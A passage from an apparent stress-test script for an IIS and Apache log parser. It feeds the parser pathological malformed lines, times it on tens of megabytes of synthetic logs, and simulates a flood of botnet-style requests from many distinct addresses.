  for (const s of [lead + '"' + ' "'.repeat(9000) + "\n", lead + '"GET / HTTP/1.1" 200 1 "' + '\\"'.repeat(9000) + "\n", " [".repeat(9000) + "\n", lead + '"GET ' + " ".repeat(15000) + '" 200 1\n', "a ".repeat(9000) + "\n"]) run("hostile " + JSON.stringify(s.slice(0, 90)), enc.encode((lead + '"GET / HTTP/1.1" 200 1\n').repeat(100) + s.repeat(Math.ceil(MB / s.length))), APACHE);
  console.log(JSON.stringify({ runs, failed, slow, slowest, uneven, long: { records: whole.records, notes: whole.notes, events: whole.events.map((e) => [e.kind, e.count]), rows: sum.total, odd: seen.view({ filters: { answer: ["odd"] }, limit: 1 }).total } }));
} else if (what === "large") {
  const out = {};
  for (const kind of ["iis", "apache"]) {
    const day = Buffer.from(M[kind]({ day: "2026-01-01", quiet: 40000, people: 300 })).toString("latin1"), parts = [];
    const two = (n) => String(n).padStart(2, "0");
    let size = 0;
    for (let i = 0; size < 6e7; i++) { const b = Buffer.from(kind === "iis" ? day.replaceAll("2026-01-01", `2026-01-${two(1 + i % 28)}`) : day.replaceAll("01/Jan", `${two(1 + i % 28)}/Jan`), "latin1"); parts.push(b); size += b.length; }
    const bytes = new Uint8Array(Buffer.concat(parts)), where = kind === "iis" ? IIS : APACHE, time = (f) => { const start = Date.now(), r = f(); return [Date.now() - start, r]; };
    const [read, r] = time(() => R.read(bytes, where)), [index, l] = time(() => R.look(bytes, where)), [search, v] = time(() => l.view({ q: "price-list" })), [again] = time(() => l.view({ q: "price-list", offset: 200 })), [sort] = time(() => l.view({ sort: "sent" }));
    out[kind] = { size, records: r.records, events: r.events.length, found: v.total, rows: l.view({}).total, took: { read, index, search, again, sort } };
  }
  // Every address and every page different, as from an attack by a botnet.
  const many = [];
  for (let i = 0; i < 300000; i++) many.push(`2026-03-07 03:12:00 10.0.0.5 GET /p${i}/${(i * 7919) % 1e6}.php id=${i} 443 - 2001:db8::${(i >> 16).toString(16)}:${(i & 65535).toString(16)} a${i % 30000} - ${i % 3 ? 404 : 200} 0 0 1`);
  const start = Date.now(), r = R.read(file(...HEAD, W3C, many.join("\n")), IIS);
  out.different = { took: Date.now() - start, records: r.records, events: r.events.length, notes: r.notes };
  console.log(JSON.stringify(out));
}
